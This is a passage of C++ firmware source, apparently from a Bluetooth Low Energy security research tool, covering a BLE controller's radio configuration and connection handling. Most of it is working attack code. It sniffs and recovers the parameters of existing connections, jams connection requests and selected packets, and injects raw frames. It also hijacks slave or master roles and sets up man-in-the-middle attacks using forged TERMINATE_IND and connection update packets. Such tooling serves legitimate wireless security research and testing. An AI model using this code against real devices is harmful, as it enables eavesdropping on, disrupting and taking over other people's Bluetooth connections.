			this->setChannel(this->activeConnectionRecovery.firstChannel);
			this->setHardwareConfiguration(this->accessAddress, this->crcInit);
			if (this->discoveryTimer != NULL) {
				this->discoveryTimer->stop();
				this->discoveryTimer->release();
				this->discoveryTimer = NULL;
			}
		}
		else if (this->controllerState == ATTACH_TO_EXISTING_CONNECTION) {
			if (this->discoveryTimer != NULL) {
				this->discoveryTimer->stop();
				this->discoveryTimer->release();
				this->discoveryTimer = NULL;
			}

            /* Pick a unique channel based on current channel map. */
            uint8_t chan1=37, chan2=37;
            this->findUniqueChannels(&chan1, &chan2);

            /* Set channel. */
            this->channel = chan1;
            this->setChannel(this->channel);

            /* Start following. */
            this->followConnection(
                CSA1,
                this->hopInterval,
                this->hopIncrement,
                this->channelMap,
                this->accessAddress,
                this->crcInit,
                20,
                6,
                0xffff, /* winOffset set to 0xffff, will wait a full hop sequence. */
                0xff
            );
	}
}

/**
 * Reset Access Address detection structure.
 **/

void BLEController::resetAccessAddressesCandidates() {
	this->activeConnectionRecovery.accessAddressCandidates.count = 0;
	for (int i=0;i<MAX_AA_CANDIDATES;i++) {
		this->activeConnectionRecovery.accessAddressCandidates.aa[i] = 0x00000000;
		this->activeConnectionRecovery.accessAddressCandidates.seen[i] = 0x00000000;
	}
}

/**
 * Check if a given Access Address is known (seen at least twice).
 **/

bool BLEController::isAccessAddressKnown(uint32_t accessAddress) {
	bool found = false;
	for (int i=0;i<MAX_AA_CANDIDATES;i++) {
		if (this->activeConnectionRecovery.accessAddressCandidates.aa[i] == accessAddress) {
            this->activeConnectionRecovery.accessAddressCandidates.seen[i]++;
            if (this->activeConnectionRecovery.accessAddressCandidates.seen[i] > 1) {
                found = true;
            }
            break;
        }
	}
	return found;
}


/**
 * Add a candidate Access Address to our list.
 *
 * This list is limited to 25 entries, when no slot is available this list
 * is sorted by candidate count and the bottom half candidates are discarded
 * before inserting a new one. This way, we keep track of the best candidates.
 **/

void BLEController::addCandidateAccessAddress(uint32_t accessAddress) {
    uint32_t x,z;
    int change;
    CandidateAccessAddresses *candidates = &this->activeConnectionRecovery.accessAddressCandidates;

    if (candidates->count < MAX_AA_CANDIDATES) {
        candidates->seen[candidates->count] = 1;
		candidates->aa[candidates->count++] = accessAddress;
    } else {
        /* No more space? Sort our list, remove half the values and add our AA. */
        do
        {
            change = 0;
            for (int i=0; i<(candidates->count - 1); i++)
            {
                for (int j=i+1; j<candidates->count; j++)
                {
                    if (candidates->seen[i] < candidates->seen[j])
                    {
                        x = candidates->seen[i];
                        candidates->seen[i] = candidates->seen[j];
                        candidates->seen[j] = x;
                        z = candidates->aa[i];
                        candidates->aa[i] = candidates->aa[j];
                        candidates->aa[j] = z;
                        change = 1;
                    }
                }
            }
        } while (change > 0);

        candidates->count /= 2;
        candidates->aa[candidates->count] = accessAddress;
        candidates->seen[candidates->count++] = 1;
    }
}


void BLEController::hopToNextDataChannel() {
	if (this->controllerState == SNIFFING_ACCESS_ADDRESS) {
		if (this->activeConnectionRecovery.accessAddressPreamble == 0xAA) {
			this->activeConnectionRecovery.accessAddressPreamble = 0x55;
			this->setAccessAddressDiscoveryConfiguration(0x55);
		}
		else {

			this->activeConnectionRecovery.accessAddressPreamble = 0xAA;


			int new_channel = (this->channel + 1) % 37;
			while (!this->activeConnectionRecovery.monitoredChannels[new_channel]) {
				new_channel = (new_channel + 1) % 37;
			}
			this->setChannel(new_channel);
			this->setAccessAddressDiscoveryConfiguration(0xAA);
		}
	}
	else if (this->controllerState == RECOVERING_CRC_INIT) {
		int new_channel = (this->channel + 1) % 37;
		while (!this->activeConnectionRecovery.monitoredChannels[new_channel]) {
			new_channel = (new_channel + 1) % 37;
		}
		this->setChannel(new_channel);
	}
	else if (this->controllerState == RECOVERING_CHANNEL_MAP) {
		if (this->activeConnectionRecovery.validPacketOccurences > 0) {
			this->activeConnectionRecovery.mappedChannels[this->channel] = MAPPED;
		}
		else {
			this->activeConnectionRecovery.mappedChannels[this->channel] = NOT_MAPPED;
		}
		int new_channel = -1;
		for (int i=0; i<37;i++) {
			if (this->activeConnectionRecovery.mappedChannels[i] == NOT_ANALYZED) {
				new_channel = i;
				break;
			}
		}
		if (new_channel != -1) {
			this->activeConnectionRecovery.validPacketOccurences = 0;
			this->setChannel(new_channel);
		}
		else {
			uint8_t channelMap[5] = {0};
			int i;

			for (i=0; i<5; i++) {
				channelMap[i] = 0;
			}

				for (i=0; i<37; i++)
				{
					channelMap[i/8] |= (this->activeConnectionRecovery.mappedChannels[i]==MAPPED)?(1 << (i%8)):0;
				}
				this->sendExistingConnectionReport(this->accessAddress, this->crcInit, channelMap, 0,0);
				this->recoverHopInterval(this->accessAddress, this->crcInit, channelMap);
				this->start();
		}
	}
}

bool BLEController::whitelistAdvAddress(bool enable,uint8_t a, uint8_t b, uint8_t c,uint8_t d, uint8_t e, uint8_t f) {
	if (this->controllerState == JAMMING_CONNECT_REQ) {
		uint8_t jammingPattern[] = {dewhiten_byte_ble(f,8,this->channel),
						dewhiten_byte_ble(e,9,this->channel),
						dewhiten_byte_ble(d,10,this->channel),
						dewhiten_byte_ble(c,11,this->channel),
						dewhiten_byte_ble(b,12,this->channel),
						dewhiten_byte_ble(a,13,this->channel)};

		uint8_t jammingMask[] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
		if (enable) this->radio->addJammingPattern(jammingPattern,jammingMask,6,7);
		else this->radio->removeJammingPattern(jammingPattern,jammingMask,6,7);
		return true;
	}
	return false;
}

bool BLEController::whitelistInitAddress(bool enable,uint8_t a, uint8_t b, uint8_t c,uint8_t d, uint8_t e, uint8_t f) {
	if (this->controllerState == JAMMING_CONNECT_REQ) {
		uint8_t jammingPattern[] = {dewhiten_byte_ble(f,2,this->channel),
						dewhiten_byte_ble(e,3,this->channel),
						dewhiten_byte_ble(d,4,this->channel),
						dewhiten_byte_ble(c,5,this->channel),
						dewhiten_byte_ble(b,6,this->channel),
						dewhiten_byte_ble(a,7,this->channel)};

		uint8_t jammingMask[] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
		if (enable) this->radio->addJammingPattern(jammingPattern,jammingMask,6,1);
		else this->radio->removeJammingPattern(jammingPattern,jammingMask,6,1);
		return true;
	}
	return false;
}


bool BLEController::whitelistConnection(bool enable,uint8_t a, uint8_t b, uint8_t c,uint8_t d, uint8_t e, uint8_t f,uint8_t ap, uint8_t bp, uint8_t cp,uint8_t dp, uint8_t ep, uint8_t fp) {
	if (this->controllerState == JAMMING_CONNECT_REQ) {
		uint8_t jammingPattern[] = {dewhiten_byte_ble(f,2,this->channel),
						dewhiten_byte_ble(e,3,this->channel),
						dewhiten_byte_ble(d,4,this->channel),
						dewhiten_byte_ble(c,5,this->channel),
						dewhiten_byte_ble(b,6,this->channel),
						dewhiten_byte_ble(a,7,this->channel),
						dewhiten_byte_ble(fp,8,this->channel),
						dewhiten_byte_ble(ep,9,this->channel),
						dewhiten_byte_ble(dp,10,this->channel),
						dewhiten_byte_ble(cp,11,this->channel),
						dewhiten_byte_ble(bp,12,this->channel),
						dewhiten_byte_ble(ap,13,this->channel)};

		uint8_t jammingMask[] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
		if (enable) this->radio->addJammingPattern(jammingPattern,jammingMask,12,1);
		else this->radio->removeJammingPattern(jammingPattern,jammingMask,12,1);
		return true;
	}
	return false;
}

void BLEController::stop() {
	this->releaseTimers();
	this->sequenceModule->reset();
	this->radio->disable();

    /* Radio is stopped, free pending TX PDU. */
    if (this->pending_txpdu != NULL) {
        free(this->pending_txpdu);
        this->pending_txpdu = NULL;
        this->pending_txpdu_length = 0;
    }
}

void BLEController::sniff() {
	this->controllerState = SNIFFING_ADVERTISEMENTS;
}

void BLEController::recoverCrcInit(uint32_t accessAddress) {
	this->controllerState = RECOVERING_CRC_INIT;
	this->activeConnectionRecovery.firstChannel = -1;
	this->activeConnectionRecovery.secondChannel = -1;

	this->accessAddress = accessAddress;
}

void BLEController::recoverChannelMap(uint32_t accessAddress, uint32_t crcInit) {
	this->controllerState = RECOVERING_CHANNEL_MAP;
	this->accessAddress = accessAddress;
	this->crcInit = crcInit;

	this->activeConnectionRecovery.firstChannel = -1;
	this->activeConnectionRecovery.secondChannel = -1;


	for (int i=0;i<37;i++) {
		if (this->activeConnectionRecovery.monitoredChannels[i]) {
			this->activeConnectionRecovery.mappedChannels[i] = NOT_ANALYZED;
		}
		else {
			this->activeConnectionRecovery.mappedChannels[i] = NOT_MONITORED;
		}
	}
}


void BLEController::recoverHopInterval(uint32_t accessAddress, uint32_t crcInit, uint8_t *channelMap) {
	this->controllerState = RECOVERING_HOP_INTERVAL;
	this->accessAddress = accessAddress;
	this->crcInit = crcInit;

	this->activeConnectionRecovery.firstChannel = -1;
	this->activeConnectionRecovery.secondChannel = -1;

	this->updateChannelsInUse(channelMap);

}

void BLEController::recoverHopIncrement(uint32_t accessAddress, uint32_t crcInit, uint8_t *channelMap, uint16_t hopInterval) {
	this->controllerState = RECOVERING_HOP_INCREMENT;
	this->accessAddress = accessAddress;
	this->crcInit = crcInit;
	this->updateChannelsInUse(channelMap);
	this->updateHopInterval(hopInterval);
}

void BLEController::attachToExistingConnection(uint32_t accessAddress, uint32_t crcInit, uint8_t *channelMap, uint16_t hopInterval, uint8_t hopIncrement) {
	this->controllerState = ATTACH_TO_EXISTING_CONNECTION;
	this->accessAddress = accessAddress;
	this->crcInit = crcInit;
	this->updateChannelsInUse(channelMap);
	this->updateHopInterval(hopInterval);
	this->updateHopIncrement(hopIncrement);
}

void BLEController::sniffAccessAddresses() {
	this->controllerState	= SNIFFING_ACCESS_ADDRESS;
}

void BLEController::setAccessAddressDiscoveryConfiguration(uint8_t preamble) {
  /* Disable the radio (and its IRQ) before touching its configuration fields,
   * so an in-flight reception can't be interpreted with a half-old/half-new
   * config. reload() below re-enables it once everything is set. */
  this->radio->disable();
  uint8_t two_bytes_preamble[] = {preamble, 0xff};
  this->radio->setPreamble(two_bytes_preamble, 2);
  this->radio->setPrefixes(0xa8,0x1f,0x9f,0xaf, 0xa9,0x00,0xFF);
  //this->radio->setPrefixes();
  this->radio->setMode(MODE_NORMAL);
  this->radio->setFastRampUpTime(true);
  this->radio->setEndianness(LITTLE);
  this->radio->setTxPower(POS8_DBM);
  this->radio->enableRssi();

  this->radio->setPhy(BLE_1MBITS);

  this->radio->setHeader(0,0,0);
  this->radio->setWhitening(NO_WHITENING);
  this->radio->setWhiteningDataIv(0);
	this->radio->disableJammingPatterns();
  this->radio->setCrc(NO_CRC);
  this->radio->setCrcSkipAddress(false);
  this->radio->setCrcSize(2);
  this->radio->setCrcInit(0xFFFF);
  this->radio->setCrcPoly(0x1021);
  this->radio->setPayloadLength(8);
  this->radio->setInterFrameSpacing(0);
  this->radio->setExpandPayloadLength(8);
  this->radio->setFrequency(BLEController::channelToFrequency(channel));
  this->radio->reload();
}
void BLEController::setReactiveJammerConfiguration(uint8_t *pattern, size_t size, int position) {
	/* See setAccessAddressDiscoveryConfiguration() for why this comes first. */
	this->radio->disable();
	this->controllerState = REACTIVE_JAMMING;
	memcpy(this->reactiveJammingPattern.pattern, pattern, size);
	this->reactiveJammingPattern.size = size;
	this->reactiveJammingPattern.position = position;
	uint8_t whitened_pattern[this->reactiveJammingPattern.size];
	for (size_t i=0;i<this->reactiveJammingPattern.size;i++) {
		whitened_pattern[this->reactiveJammingPattern.size - 1 - i] = dewhiten_byte_ble(this->reactiveJammingPattern.pattern[i], this->reactiveJammingPattern.position+i, this->channel);
	}
	this->radio->setPreamble(whitened_pattern,(size <= 4 ? size  : 4));
	this->radio->setPrefixes();
	this->radio->setMode(MODE_JAMMER);
	this->radio->setFastRampUpTime(true);
	this->radio->setEndianness(LITTLE);
	this->radio->setTxPower(POS8_DBM);
	this->radio->disableRssi();
	this->radio->setPhy(BLE_1MBITS);
	this->radio->setHeader(0,0,0);
	this->radio->setWhitening(NO_WHITENING);
	this->radio->setWhiteningDataIv(0);
	this->radio->disableJammingPatterns();
	this->radio->setCrc(NO_CRC);
	this->radio->setCrcSkipAddress(true);

	this->radio->setCrcSize(0);
	this->radio->setPayloadLength(4);
	this->radio->setInterFrameSpacing(0);
	this->radio->setExpandPayloadLength(4);

	//this->radio->setJammingInterval(30000); // prevent jamming the same packet multiple times
	this->radio->setFrequency(BLEController::channelToFrequency(this->channel));
	this->radio->reload();

}
void BLEController::setJammerConfiguration() {
	/* See setAccessAddressDiscoveryConfiguration() for why this comes first. */
	this->radio->disable();
	this->controllerState = JAMMING_CONNECT_REQ;
	uint8_t connectReq[4] = {dewhiten_byte_ble(0x05,0,this->channel),0x8e,0x89,0xbe};
	this->radio->setPrefixes(dewhiten_byte_ble(0x45,0,this->channel), dewhiten_byte_ble(0x85,0,this->channel), dewhiten_byte_ble(0xc5,0,this->channel));
	this->radio->setPreamble(connectReq,4);
	this->radio->setMode(MODE_JAMMER);
	this->radio->setFastRampUpTime(true);
	this->radio->setEndianness(LITTLE);
	this->radio->setTxPower(POS8_DBM);
	this->radio->disableRssi();
	this->radio->setPhy(BLE_1MBITS);
	this->radio->setHeader(0,0,0);
	this->radio->setWhitening(NO_WHITENING);
	this->radio->setJammingPatternsCounter(8+2*6*8);
	this->radio->enableJammingPatterns();
	this->radio->setCrc(NO_CRC);
	this->radio->setCrcSkipAddress(false);
	this->radio->setCrcSize(0);
	this->radio->setPayloadLength(20);
	this->radio->setInterFrameSpacing(0);
	this->radio->setExpandPayloadLength(20);
	this->radio->setFrequency(BLEController::channelToFrequency(channel));
	this->radio->reload();
}

void BLEController::setCrcRecoveryConfiguration(uint32_t accessAddress) {
	/* See setAccessAddressDiscoveryConfiguration() for why this comes first. */
	this->radio->disable();
	this->accessAddress = accessAddress;
	uint8_t accessAddressPreamble[4] = {(uint8_t)((accessAddress & 0xFF000000) >> 24),
						(uint8_t)((accessAddress & 0x00FF0000) >> 16),
						(uint8_t)((accessAddress & 0x0000FF00) >> 8),
						(uint8_t)(accessAddress & 0x000000FF)};
	this->radio->setPreamble(accessAddressPreamble,4);
	this->radio->setPrefixes();
	this->radio->setMode(MODE_NORMAL);
	this->radio->setFastRampUpTime(true);
	this->radio->setEndianness(LITTLE);
	this->radio->setTxPower(POS8_DBM);
	this->radio->disableRssi(); // prevent time overhead in connected mode
	this->radio->setPhy(BLE_1MBITS);
	this->radio->setHeader(0,0,0);
	this->radio->setWhitening(HARDWARE_WHITENING);
	this->radio->setWhiteningDataIv(this->channel);
	this->radio->disableJammingPatterns();
	this->radio->setCrc(NO_CRC);
	this->radio->setCrcSkipAddress(true);
	this->radio->setCrcSize(3);
	this->radio->setCrcInit(0);
	this->radio->setCrcPoly(0x100065B);
	this->radio->setPayloadLength(10);
	this->radio->setInterFrameSpacing(0);
	this->radio->setExpandPayloadLength(10);
	this->radio->setFrequency(BLEController::channelToFrequency(channel));
	this->radio->reload();
}

bool BLEController::rawInject(uint8_t* pdu, size_t size, int channel, uint32_t access_address) {
		uint32_t oldAccessAddress = this->accessAddress;
		uint32_t oldCrcInit = this->crcInit;
		int oldChannel = this->channel;
		this->channel = channel;
		this->setHardwareConfiguration(access_address, access_address == 0x8e89bed6 ? 0x555555 : oldCrcInit);

		this->radio->send(pdu, size, BLEController::channelToFrequency(channel),channel);
		nrf_delay_us(100 + size * 8);
		// Restore previous configuration
		this->accessAddress = oldAccessAddress;
		this->crcInit = oldCrcInit;
		this->channel = oldChannel;
		this->setHardwareConfiguration(this->accessAddress, this->crcInit);
		return true;
}

void BLEController::setHardwareConfiguration(uint32_t accessAddress, uint32_t crcInit) {
	/* See setAccessAddressDiscoveryConfiguration() for why this comes first:
	 * this is called live (e.g. from disconnect()/initializeConnection())
	 * while the radio may still be receiving, and every setter below mutates
	 * shared Radio state the IRQ reads to interpret a completing packet. */
	this->radio->disable();
	this->accessAddress = accessAddress;
	this->crcInit = crcInit;
	uint8_t accessAddressPreamble[4] = {(uint8_t)((accessAddress & 0xFF000000) >> 24),
						(uint8_t)((accessAddress & 0x00FF0000) >> 16),
						(uint8_t)((accessAddress & 0x0000FF00) >> 8),
						(uint8_t)(accessAddress & 0x000000FF)};
	this->radio->setPreamble(accessAddressPreamble,4);
	this->radio->setPrefixes();
	this->radio->setMode(MODE_NORMAL);
	this->radio->setFastRampUpTime(true);
	this->radio->setEndianness(LITTLE);
	this->radio->setTxPower(POS8_DBM);
	if (accessAddress == 0x8e89bed6) {
		this->radio->enableRssi();
	}
	else {
		this->radio->disableRssi(); // prevent time overhead in connected mode
		//this->radio->enableMatch(9 + 1*8);
	}
	this->radio->setPhy(BLE_1MBITS);
	this->radio->setHeader(1,8,0);
	this->radio->setWhitening(HARDWARE_WHITENING);
	this->radio->setWhiteningDataIv(this->channel);
	this->radio->disableJammingPatterns();
	this->radio->setCrc(HARDWARE_CRC);
	this->radio->setCrcSkipAddress(true);
	this->radio->setCrcSize(3);
	this->radio->setCrcInit(crcInit);
	this->radio->setCrcPoly(0x100065B);
	this->radio->setPayloadLength(40);
	this->radio->setInterFrameSpacing(0);
	this->radio->setExpandPayloadLength(0);
	this->radio->setFrequency(BLEController::channelToFrequency(channel));
	this->radio->reload();
}

void BLEController::startScanning(bool active) {
    /* Enable scanning. */
	this->controllerState = SCANNING;
	this->activeScanning = active;
}

void BLEController::followAdvertisingDevice(uint8_t a,uint8_t b,uint8_t c,uint8_t d,uint8_t e,uint8_t f) {
	this->controllerState = COLLECTING_ADVINTERVAL;
	this->setFilter(true, a,b,c,d,e,f, FilterMode::RxOnly);
	this->collectedIntervals = 0;
	this->setChannel(37);
}

void BLEController::calculateAdvertisingIntervals() {
	uint32_t intervals[ADV_REPORT_SIZE];
	for (int i=0;i<ADV_REPORT_SIZE;i++) {
		intervals[i] = this->timestampsThirdChannel[i] - this->timestampsFirstChannel[i];
	}
	sort_array(intervals,ADV_REPORT_SIZE);
	int firstQuartile = (int)((1/4)*(ADV_REPORT_SIZE+1));
	uint32_t interval = (uint32_t)(intervals[firstQuartile]/2);
	this->sendAdvIntervalReport(interval);
	this->setChannel(37);
	this->controllerState = SNIFFING_ADVERTISEMENTS;
	this->collectedIntervals = 0;
}
void BLEController::setFilter(bool hardwareFilter, uint8_t a,uint8_t b,uint8_t c,uint8_t d,uint8_t e,uint8_t f, FilterMode mode) {
	this->filter.bytes[0] = a;
	this->filter.bytes[1] = b;
	this->filter.bytes[2] = c;
	this->filter.bytes[3] = d;
	this->filter.bytes[4] = e;
	this->filter.bytes[5] = f;

	if (hardwareFilter) {
		this->softwareFilterEnabled = false;
		if (a == 0xFF && b == 0xFF && c == 0xFF && d == 0xFF && e == 0xFF && f == 0xFF) {
			//this->radio->disable();
			this->radio->disableFilter();
			this->radio->reload();
		}
		else {

			//this->radio->disable();
			this->radio->enableFilter(this->filter, mode);
			this->radio->reload();
		}
	}
	else {
		this->softwareFilterEnabled = true;
		this->radio->disableFilter();
		this->radio->reload();
	}
}

void BLEController::advertise(uint8_t *advertisingData, size_t advertisingDataSize, uint8_t *scanData, size_t scanDataSize, bool connectable, uint32_t interval) {
	this->releaseTimers();
	memcpy(this->advertisingData.advertisingData, advertisingData, advertisingDataSize);
	memcpy(this->advertisingData.scanData, scanData, scanDataSize);
	this->advertisingData.advertisingDataSize = advertisingDataSize;
	this->advertisingData.scanDataSize = scanDataSize;
	this->advertisingData.connectable = connectable;
	this->advertisingData.advertisingInterval = interval;
	this->advertisingData.advertisingDelay = 0;
	this->controllerState = ADVERTISING;


}

bool BLEController::newAdvertisingTransmission() {
	if (this->advertisingTimer == NULL) {
		this->advertisingTimer = this->timerModule->getTimer();
	}
	this->advertisingTimer->setMode(REPEATED);
	this->advertisingTimer->setCallback((ControllerCallback)&BLEController::newAdvertisingTransmission, this);
	this->advertisingTimer->update(this->channel != 39 ? 5000 : (this->advertisingData.advertisingInterval * 625) - 5000*2);

	if (!this->advertisingTimer->isStarted()) this->advertisingTimer->start();

	if (this->channel == 37) {
		this->setChannel(38);
	}
	else if (this->channel == 38) {
		this->setChannel(39);
	}
	else if (this->channel == 39) {
		this->setChannel(37);
	}
	else {
		this->setChannel(37);
	}

    /* Consider our last pending PDU sent, so we free the previous buffer. */
    if (this->pending_txpdu != NULL) {
        free(this->pending_txpdu);
    }

	// Configure radio to monitor only advertisements from targeted device (hardware filter needed)
	this->setFilter(false, this->own.bytes[5], this->own.bytes[4],this->own.bytes[3], this->own.bytes[2], this->own.bytes[1],this->own.bytes[0], FilterMode::RxOnly);

	this->advertisingData.lastAdvertisingEvent = this->timerModule->getTimestamp();
	BLEPacket::forgeAdvInd(&this->pending_txpdu, &this->pending_txpdu_length, this->own.bytes, this->ownRandom, this->advertisingData.advertisingData, this->advertisingData.advertisingDataSize);
	this->radio->send(this->pending_txpdu, this->pending_txpdu_length, BLEController::channelToFrequency(this->channel),this->channel);
	bsp_board_led_invert(0);
	return true;
}


void BLEController::followConnection(
        ChanSelAlg csa, uint16_t hopInterval, uint8_t hopIncrement, uint8_t *channelMap,uint32_t accessAddress,
        uint32_t crcInit, int masterSCA, uint16_t latency, uint16_t winOffset, uint8_t winSize)
{
    // Transmit window starts at transmitDelay + transmitWindowOffset.
    unsigned long transmitWindow = 1250UL + (winOffset * 1250L);
    unsigned long transmitWindowEnd = transmitWindow + (winSize * 1250L);

    /* 
     * Special case: when winOffset is set to 0xFFFF, we listen on the current channel 
     * until we get a valid packet. Timeout is set to 37*hopInterval to allow sync check
     * once we've looped over the entire channel sequence.
     */
    if (winOffset == 0xffff) {
        transmitWindow = 1250UL;
        transmitWindowEnd = 37 * hopInterval * 1250;
    }

	// We update the parameters needed to follow the connection
	this->updateHopInterval(hopInterval);
	this->updateHopIncrement(hopIncrement);
	this->updateChannelsInUse(channelMap);

	this->controllerState = SNIFFING_CONNECTION;

	this->latency = latency;

	this->packetCount = 0;
	this->connectionEventCount = 0;

	this->mdCount = 0;

	// Reset attack status
	this->attackStatus.attack = BLE_ATTACK_NONE;
	this->attackStatus.running = false;
	this->attackStatus.injecting = false;
	this->attackStatus.successful = false;

	// Initially, we are not synchronized
	this->sync = false;

	// This counter indicates if we have lost the connection
	this->desyncCounter = 0;


    // Save current channel selection algorithm.
    this->csa = csa;

    // Initialize CSA2 counter and channel ID if selected.
    if (this->csa == CSA2) {
        this->csa2_chan_id = ((accessAddress & 0xffff0000)>>16) ^ (accessAddress & 0x0000ffff);
    }
    
	// We calculate the first channel (use the current channel when winSize is set 0xff)
    if (winSize != 0xFF) {
        this->lastUnmappedChannel = 0;
        this->channel = this->nextChannel();
    } else {
        this->lastUnmappedChannel = this->channel;
    }


	// No connection update is expected
	this->clearConnectionUpdate();
    this->clearPhyUpdate();

	/*
	uint8_t reject_ind[] = {0x03,0x02, 0x0d, 0x06};
	this->setAttackPayload(reject_ind, 4);
	this->startAttack(BLE_ATTACK_FRAME_INJECTION_TO_MASTER);
	*/
	// Radio configuration
	this->setHardwareConfiguration(accessAddress, crcInit);


	// Timers configuration
	if (this->connectionTimer == NULL) {
        // First packet will be transmitted no early than window delay (1.25ms) + window offset.
        // We need to update our timer once our connection synchronized (when in follow mode).
		this->connectionTimer = this->timerModule->getTimer();
		this->connectionTimer->setMode(SINGLE_SHOT);
		this->connectionTimer->setCallback((ControllerCallback)&BLEController::goToNextChannel, this);
		this->connectionTimer->update(transmitWindow - 350);
	}
	this->masterSCA = masterSCA;
	this->slaveSCA = 20;


	if (this->timeoutTimer == NULL) {
        // After transmitWindowEnd, connection is considered as not successfully initiated.
		this->timeoutTimer = this->timerModule->getTimer();
		this->timeoutTimer->setMode(SINGLE_SHOT);
		this->timeoutTimer->setCallback((ControllerCallback)&BLEController::checkSynchronization, this);
		this->timeoutTimer->update(transmitWindowEnd);
		this->timeoutTimer->start();
	}
}

bool BLEController::checkSynchronization() {
	if (this->sync) {
		this->sendConnectionReport(CONNECTION_STARTED);
	}
	else {
		this->releaseTimers();

		// We are not synchronized anymore
		this->sync = false;
	
        // Send a connection lost event.
		this->sendConnectionReport(CONNECTION_LOST);

        // We are not waiting for an update
		this->clearConnectionUpdate();
        this->clearPhyUpdate();

		if (this->controllerState == CONNECTION_INITIATION || this->controllerState == SIMULATING_MASTER) {
			this->connect(
				this->connectionInitiationData.responder.bytes,
				this->connectionInitiationData.responderRandom,
				this->connectionInitiationData.accessAddress,
				this->connectionInitiationData.crcInit,
				this->connectionInitiationData.windowSize,
				this->connectionInitiationData.windowOffset,
				this->connectionInitiationData.hopInterval,
				this->connectionInitiationData.slaveLatency,
				this->connectionInitiationData.timeout,
				this->connectionInitiationData.sca,
				this->connectionInitiationData.hopIncrement,
				this->connectionInitiationData.channelMap
			);
		}
		else {
            /* Exit slave mode if connection failed. */
            if (this->controllerState == CONNECTION_INITIATION_SLAVE) {
                this->exitSlaveMode();
            }
			
            // Reconfigure radio to receive advertisements
			this->setHardwareConfiguration(0x8e89bed6,0x555555);
			
            // Reset the channel
			this->setChannel(this->lastAdvertisingChannel);

            // Back to advertisements sniffing
			this->controllerState = SNIFFING_ADVERTISEMENTS;

			//Core::instance->getLedModule()->off(LED2);
		}
	}
	return false;
}

void BLEController::prepareInjectionToMaster() {
	this->controllerState = INJECTING_TO_MASTER;
	this->attackStatus.injecting = true;
}

void BLEController::prepareInjectionToSlave() {
	this->controllerState = INJECTING_TO_SLAVE;
}

void BLEController::prepareSlaveHijacking() {
	// Reset the hijacking counter
	this->attackStatus.hijackingCounter = 0;

	// Forge and configure a terminate_ind packet for injection to slave
	uint8_t *terminate_ind;
	size_t terminate_ind_size;
	BLEPacket::forgeTerminateInd(&terminate_ind, &terminate_ind_size,0x13);
	this->setAttackPayload(terminate_ind,terminate_ind_size);

	// Release the memory
	free(terminate_ind);
}

void BLEController::prepareMasterRelatedHijacking() {
	// Configure the update instant as current connection event count + 100
	this->attackStatus.nextInstant = this->connectionEventCount + 100;

	// Forge and configure a connection update request packet for injection to slave
	uint8_t *connection_update;
	size_t connection_update_size;
	BLEPacket::forgeConnectionUpdateRequest(&connection_update,
						&connection_update_size,
						2 /* WinSize */,
						4 /* WinOffset */,
						this->hopInterval /* Hop Interval */,
						0 /* Latency */,
						600 /*timeout*/,
						this->attackStatus.nextInstant /* Instant */);
	this->setAttackPayload(connection_update, connection_update_size);

	// Release the memory
	free(connection_update);
}

void BLEController::startAttack(BLEAttack attack) {
	this->slavePayload.transmitted = true;
    this->slavePayload.loaded = false;
	this->masterPayload.transmitted = true;
    this->masterPayload.loaded = false;

	this->attackStatus.attack = attack;
	this->attackStatus.running = true;
	this->attackStatus.successful = false;
	this->attackStatus.injecting = false;
	this->attackStatus.injectionCounter = 0;
	if (attack == BLE_ATTACK_FRAME_INJECTION_TO_MASTER) {
		this->prepareInjectionToMaster();
	}
	else {
		this->prepareInjectionToSlave();
	}
	this->sendConnectionReport(ATTACK_STARTED);

	if (attack == BLE_ATTACK_SLAVE_HIJACKING) {
		this->prepareSlaveHijacking();
	}
	else if (attack == BLE_ATTACK_MASTER_HIJACKING || attack == BLE_ATTACK_MITM) {
		this->prepareMasterRelatedHijacking();
	}
}

bool BLEController::isSlavePayloadTransmitted() {
	return this->slavePayload.transmitted;
}
bool BLEController::isMasterPayloadTransmitted() {
	return this->masterPayload.transmitted;
}


void BLEController::executeInjectionToSlave() {
	// If needed, configure the injection timer
	if (this->injectionTimer == NULL) {
		this->injectionTimer = this->timerModule->getTimer();
		this->injectionTimer->setMode(SINGLE_SHOT);

		// The inject callback method will be triggered when the timer reach its thresold value
		this->injectionTimer->setCallback((ControllerCallback)&BLEController::inject, this);
	}
}

void BLEController::executeInjectionToMaster() {
	// Enter slave injection mode with an IFS of 145us  (we want to transmit before the legitimate slave)
	this->enterSlaveInjectionMode(145);

	// Forge an empty data packet with MD bit set to 1
	//uint8_t tx_buffer[2];

	/*tx_buffer[0] = (0x01 & 0xF3) | (this->simulatedSlaveSequenceNumbers.nesn  << 2) | (this->simulatedSlaveSequenceNumbers.sn << 3) | (1 << 4); // MD = 1
	tx_buffer[1] = 0x00;
	this->radio->updateTXBuffer(tx_buffer,2);
	*/
	 // Dirty version : working
	 this->attackStatus.payload[0] = (this->attackStatus.payload[0] & 0xF3) | (this->simulatedSlaveSequenceNumbers.nesn  << 2) | (this->simulatedSlaveSequenceNumbers.sn << 3); // MD = 1
	 this->radio->updateTXBuffer(this->attackStatus.payload,this->attackStatus.size);
	 this->simulatedSlaveSequenceNumbers.sn = (this->simulatedSlaveSequenceNumbers.sn + 1) % 2; // necessary ?
	 //this->simulatedSlaveSequenceNumbers.nesn = (this->simulatedSlaveSequenceNumbers.nesn + 1) % 2; // necessary ?
	//this->setEmptyTransmitIndicator(true);

}

void BLEController::executeMasterRelatedHijacking() {
	if (this->masterTimer == NULL) {
		this->masterTimer = TimerModule::instance->getTimer();
		this->masterTimer->setMode(REPEATED);
		this->masterTimer->setCallback((ControllerCallback)&BLEController::masterRoleCallback, this);
	}
	this->controllerState = (this->attackStatus.attack == BLE_ATTACK_MASTER_HIJACKING ? SYNCHRONIZING_MASTER : SYNCHRONIZING_MITM);
}

void BLEController::executeAttack() {
	if (this->attackStatus.running && !this->attackStatus.successful) {
		if (this->attackStatus.attack == BLE_ATTACK_FRAME_INJECTION_TO_MASTER) {
			if (this->attackStatus.injecting) {
				this->executeInjectionToMaster();
				this->attackStatus.injectionCounter++;
			}
		}
		else {
			this->executeInjectionToSlave();
		}
	}
	// If the injection has been successful and we have to hijack master or perform MiTM, start master callback (attack step 2)
	if (this->attackStatus.successful && this->controllerState == INJECTING_TO_SLAVE) {
		if (this->attackStatus.attack == BLE_ATTACK_MASTER_HIJACKING || this->attackStatus.attack == BLE_ATTACK_MITM) {
				this->executeMasterRelatedHijacking();
		}
	}
